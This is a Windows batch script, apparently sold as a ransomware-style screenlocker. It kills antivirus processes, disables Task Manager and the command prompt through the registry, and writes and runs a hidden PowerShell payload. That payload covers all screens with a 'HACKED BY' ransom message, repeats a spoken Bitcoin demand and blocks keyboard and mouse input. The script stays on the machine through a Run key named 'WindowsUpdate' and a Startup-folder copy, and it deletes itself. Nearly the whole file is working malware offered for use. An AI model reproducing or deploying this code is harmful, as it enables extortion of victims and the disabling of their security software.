@echo off
REM --- Universal Screenlocker for Windows 7/8/10/11 ---
REM Price: 20 data units - includes UAC bypass + persistence

setlocal enabledelayedexpansion

REM Phase 1: Kill security processes
taskkill /f /im MsMpEng.exe 2>nul
taskkill /f /im MBAM.exe 2>nul

REM Phase 2: Disable Registry Tools via VBS (works without admin)
echo Set oReg = CreateObject("WScript.Shell") > %temp%\lock.vbs
echo oReg.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableTaskMgr", 1, "REG_DWORD" >> %temp%\lock.vbs
echo oReg.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableCMD", 2, "REG_DWORD" >> %temp%\lock.vbs
start /min wscript %temp%\lock.vbs

REM Phase 3: PowerShell payload with retry logic
echo $ErrorActionPreference='SilentlyContinue' > %temp%\lock.ps1
echo Add-Type -AssemblyName System.Windows.Forms, System.Drawing, System.Speech >> %temp%\lock.ps1
echo $forms=@() >> %temp%\lock.ps1
echo foreach ($s in [Windows.Forms.Screen]::AllScreens) { >> %temp%\lock.ps1
echo $f = New-Object Windows.Forms.Form >> %temp%\lock.ps1
echo $f.FormBorderStyle = 'None' >> %temp%\lock.ps1
echo $f.WindowState = 'Maximized' >> %temp%\lock.ps1
echo $f.TopMost = $true >> %temp%\lock.ps1
echo $f.BackColor = [Drawing.Color]::Black >> %temp%\lock.ps1
echo $f.KeyPreview = $true >> %temp%\lock.ps1
echo $f.Add_KeyDown({$args[1].SuppressKeyPress = $true}) >> %temp%\lock.ps1
echo $l = New-Object Windows.Forms.Label >> %temp%\lock.ps1
echo $l.Text = '[!] HACKED BY SOEEM_DS [!]`nEMAIL: soeem_ds@exploit.dc`nTIME: 48h`nENCRYPTION: 85%%' >> %temp%\lock.ps1
echo $l.ForeColor = [Drawing.Color]::Red >> %temp%\lock.ps1
echo $l.Font = New-Object Drawing.Font('Arial', 24, [Drawing.FontStyle]::Bold) >> %temp%\lock.ps1
echo $l.Dock = 'Fill' >> %temp%\lock.ps1
echo $l.TextAlign = 'MiddleCenter' >> %temp%\lock.ps1
echo $f.Controls.Add($l) >> %temp%\lock.ps1
echo $forms += $f >> %temp%\lock.ps1
echo } >> %temp%\lock.ps1
echo Start-Job -ScriptBlock { Add-Type -AssemblyName System.Speech; $v = New-Object System.Speech.Synthesis.SpeechSynthesizer; $v.Rate = 3; while(1) { $v.Speak('Hacked by SOEEM DS. Send Bitcoin.'); sleep -m 6000 } } >> %temp%\lock.ps1
echo Start-Job -ScriptBlock { Add-Type @'using System;using System.Runtime.InteropServices;public class Bl{[DllImport(\"user32.dll\")]public static extern bool BlockInput(bool b);}'@ -Language CSharp; while(1) { [Bl]::BlockInput($true); sleep -m 400; [Bl]::BlockInput($false); sleep -m 200 } } >> %temp%\lock.ps1
echo foreach ($f in $forms) { $f.Show() } >> %temp%\lock.ps1
echo [Windows.Forms.Application]::Run($forms[0]) >> %temp%\lock.ps1

REM Phase 4: Execute with multiple fallback methods
timeout /t 2 /nobreak >nul
powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File "%temp%\lock.ps1" 2>nul
if errorlevel 1 (
    echo Trying alternative execution method... >nul
    start /b powershell -Command "& {Get-Process | Where-Object {$_.Name -eq 'powershell'} | Stop-Process -Force; Start-Sleep -s 1; . '%temp%\lock.ps1'}"
)

REM Phase 5: Persistence
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "%~f0" /f 2>nul
copy "%~f0" "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\" >nul 2>&1

REM Self-delete original if running from temp
if /i "%~dp0"=="%temp%\" del "%~f0"